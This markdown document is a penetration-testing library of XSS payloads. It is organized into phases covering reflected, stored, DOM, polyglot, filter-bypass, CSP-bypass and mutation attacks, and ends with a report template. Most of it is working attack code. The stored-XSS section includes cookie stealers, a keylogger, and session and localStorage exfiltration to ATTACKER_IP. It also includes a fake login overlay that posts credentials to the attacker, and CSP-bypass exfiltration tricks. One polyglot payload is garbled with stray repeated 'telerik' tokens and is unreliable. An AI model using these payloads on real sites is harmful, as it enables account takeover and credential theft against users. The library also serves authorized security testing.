# XSS Payload Library

## Overview
Cross-Site Scripting (XSS) payload collection covering reflected, stored, and DOM-based
attacks. Includes polyglot payloads, filter bypass techniques using event handlers, SVG,
MathML, and template literals. Also covers CSP bypass strategies and mutation XSS for
advanced engagements. All payloads are categorized by context and bypass type.

## Prerequisites
```bash
# On attacker — Kali Linux
sudo apt-get update && sudo apt-get install -y burpsuite

# XSS tools
pip install xsstrike

# Out-of-band callback server for blind XSS
# Use Burp Collaborator, interact.sh, or:
python3 -m http.server 8080 &

mkdir -p /workspace/output/TARGET_xss
```

---

## Phase 1: Reflected XSS Payloads

Payloads that execute immediately when the victim visits a crafted URL.

```bash
# Basic payloads — test which contexts are unfiltered
<script>alert(1)</script>
<script>alert(document.domain)</script>
<script>alert(String.fromCharCode(88,83,83))</script>

# Without script tags
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>

# Inside HTML attributes
" onfocus=alert(1) autofocus="
" onmouseover=alert(1) "
' onfocus='alert(1)' autofocus='

# Inside JavaScript context
';alert(1)//
";alert(1)//
</script><script>alert(1)</script>
'-alert(1)-'

# Inside URL / href context
javascript:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

# Automation with XSStrike
xsstrike -u "http://TARGET/search?q=test" --crawl \
  2>&1 | tee /workspace/output/TARGET_xss/xsstrike_results.txt
```

---

## Phase 2: Stored XSS Payloads

Persistent payloads injected into database fields, displayed to other users.

```bash
# Classic stored XSS (comment fields, profile names, etc.)
<script>fetch('http://ATTACKER_IP:8080/steal?c='+document.cookie)</script>

# Cookie stealer
<script>new Image().src='http://ATTACKER_IP:8080/steal?c='+document.cookie</script>

# Keylogger injection
<script>
document.onkeypress=function(e){
  fetch('http://ATTACKER_IP:8080/log?k='+e.key)
}
</script>

# Session hijacking via stored XSS
<script>
fetch('http://ATTACKER_IP:8080/hijack',{
  method:'POST',
  body:JSON.stringify({
    cookie:document.cookie,
    url:location.href,
    localStorage:JSON.stringify(localStorage)
  })
})
</script>

# Phishing form overlay
<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:white;z-index:9999">
<h2>Session expired. Please login again.</h2>
<form action="http://ATTACKER_IP:8080/phish" method="POST">
<input name="user" placeholder="Username"><br>
<input name="pass" type="password" placeholder="Password"><br>
<button type="submit">Login</button>
</form></div>
```

---

## Phase 3: DOM-Based XSS Payloads

Exploit client-side JavaScript that processes user input unsafely.

```bash
# Common DOM sinks to target:
# document.write(), innerHTML, eval(), setTimeout(), location.href
# window.location, document.referrer, document.URL, location.hash

# Payload via URL fragment (never sent to server)
http://TARGET/page#<img src=x onerror=alert(1)>

# Via document.write
http://TARGET/page?name=<script>alert(1)</script>
# If the page does: document.write('<h1>' + param + '</h1>')

# Via innerHTML
http://TARGET/page#<img src=x onerror=alert(1)>
# If the page does: element.innerHTML = location.hash.substr(1)

# Via eval / setTimeout
http://TARGET/page?callback=alert(1)
# If the page does: eval(params.callback) or setTimeout(params.callback, 0)

# DOM clobbering
<form id=x><input name=y value=alert(1)>
# Exploits code that accesses x.y expecting a different element

# Prototype pollution leading to XSS
?__proto__[innerHTML]=<img src=x onerror=alert(1)>
```

---

## Phase 4: Polyglot and Advanced Payloads

Single payloads that work across multiple injection contexts.

```bash
# Polyglot XSS — works in HTML, attribute, script, and URL contexts
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%%0telerik0telerik11telerik22telerik33telerik44telerik55\\telerik66telerik77telerik88telerik99\\xss//&lpar;alert&lpar;1&rpar;)//</stYle/telerik</telerik</titLe/telerik</telerik</teXtarEa/telerik</telerik</scRipt/telerik--telerik>telerik<sVg/telerik<sVg/oNloAd=alert(1)//>telerik<img telerik src=x onerror=alert(1)//>

# Simpler polyglot
'"><img src=x onerror=alert(1)>

# SVG-based
<svg><script>alert(1)</script></svg>
<svg/onload=alert(1)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>

# MathML-based
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>

# Template literal injection (ES6)
${alert(1)}
`${alert(1)}`

# Angular template injection (AngularJS)
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}

# Vue.js template injection
{{_openBlock.constructor('alert(1)')()}}
```

---

## Phase 5: Filter Bypass Techniques

Evade XSS filters and sanitizers using encoding and alternative syntax.

```bash
# Case variation
<ScRiPt>alert(1)</sCrIpT>
<IMG SRC=x ONERROR=alert(1)>

# HTML entity encoding
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>
<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">click</a>

# Hex encoding
<img src=x onerror=\x61\x6c\x65\x72\x74(1)>

# Unicode encoding
<img src=x onerror=\u0061\u006c\u0065\u0072\u0074(1)>

# Null byte injection
<scr\x00ipt>alert(1)</script>

# Newline/tab insertion
<img src=x onerror=a&#10;l&#10;e&#10;r&#10;t(1)>
<script>a%0alert(1)</script>

# Double encoding
%253Cscript%253Ealert(1)%253C%252Fscript%253E

# Tag manipulation
<<script>alert(1)//<</script>
<scr<script>ipt>alert(1)</scr</script>ipt>

# Event handler alternatives
<body/onhashchange=alert(1)><a href=#>click
<input type=image src=x onerror=alert(1)>
<object data=javascript:alert(1)>
<iframe src=javascript:alert(1)>
<embed src=javascript:alert(1)>

# Using constructor
<img src=x onerror=window['alert'](1)>
<img src=x onerror=this['ale'+'rt'](1)>
<img src=x onerror=[].constructor.constructor('alert(1)')()>

# Without parentheses
<img src=x onerror=alert`1`>
<img src=x onerror=location='javascript:alert%281%29'>
<img src=x onerror=throw~delete~alert``>
```

---

## Phase 6: CSP Bypass Techniques

Circumvent Content Security Policy headers that restrict inline scripts.

```bash
# Check current CSP
curl -sI http://TARGET/ | grep -i content-security-policy

# If script-src includes 'unsafe-eval'
<script>eval('alert(1)')</script>

# If script-src includes a CDN (e.g., cdnjs.cloudflare.com)
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script>
<div ng-app ng-csp><p ng-click="$event.view.alert(1)">Click me</p></div>

# JSONP endpoint abuse (if allowed domain has JSONP)
<script src="https://allowed-domain.com/jsonp?callback=alert(1)//"></script>

# Base tag injection (redirect script loads)
<base href="http://ATTACKER_IP/">
# Now relative script paths load from attacker server

# If CSP has strict-dynamic
# Inject via existing trusted script (gadget-based bypass)

# If CSP allows data: URIs
<script src="data:text/javascript,alert(1)"></script>

# Meta redirect (bypass connect-src)
<meta http-equiv="refresh" content="0;url=http://ATTACKER_IP/steal?c=COOKIE">

# Using Web Workers if worker-src is misconfigured
<script>new Worker('data:text/javascript,fetch("http://ATTACKER_IP/steal?c="+document.cookie)')</script>
```

---

## Phase 7: Mutation XSS (mXSS)

Exploit browser HTML parser mutations that transform safe-looking markup into executable code.

```bash
# Browser parsing re-interpretation
<listing>&lt;img src=1 onerror=alert(1)&gt;</listing>
# Some sanitizers see escaped HTML, but the browser re-parses <listing> content

# Namespace confusion
<svg><style><img src=x onerror=alert(1)>
# SVG namespace treats <style> differently than HTML namespace

# Form/table mutations
<form><math><mtext><form><mglyph><svg><mtext><textarea><path id="</textarea><img src=x onerror=alert(1)>">

# DOMPurify bypass patterns (version-specific)
<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>
<svg></p><style><g title="</style><img src=x onerror=alert(1)>">

# noscript mutation
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

---

## Report Template

```bash
cat > /workspace/output/TARGET_xss/report.md << 'RPTEOF'
# XSS Assessment — Engagement Report

## Target
- **Application:** http://TARGET
- **Date:** $(date -u +"%Y-%m-%d %H:%M UTC")
- **CSP Policy:** script-src 'self' cdn.example.com

## Vulnerabilities Found

| # | Type      | Location        | Payload                              | Impact        |
|---|-----------|-----------------|--------------------------------------|---------------|
| 1 | Reflected | /search?q=      | <svg/onload=alert(1)>                | Cookie theft  |
| 2 | Stored    | /profile/bio    | <img src=x onerror=fetch(...)>       | Account hijack|
| 3 | DOM-based | /page#payload   | #<img src=x onerror=alert(1)>        | Session steal |
| 4 | CSP bypass| /api/jsonp      | JSONP callback injection             | Full XSS      |

## Proof of Concept
- Session cookies stolen via stored XSS in profile bio field
- Admin session hijacked, demonstrating full account takeover

## Recommendations
1. Implement context-aware output encoding (HTML, JS, URL, CSS)
2. Deploy strict CSP: script-src 'nonce-{random}' 'strict-dynamic'
3. Use HttpOnly and Secure flags on session cookies
4. Sanitize with DOMPurify (latest version) for rich-text inputs
5. Enable X-XSS-Protection and X-Content-Type-Options headers
RPTEOF

echo "[+] Report saved to /workspace/output/TARGET_xss/report.md"
```
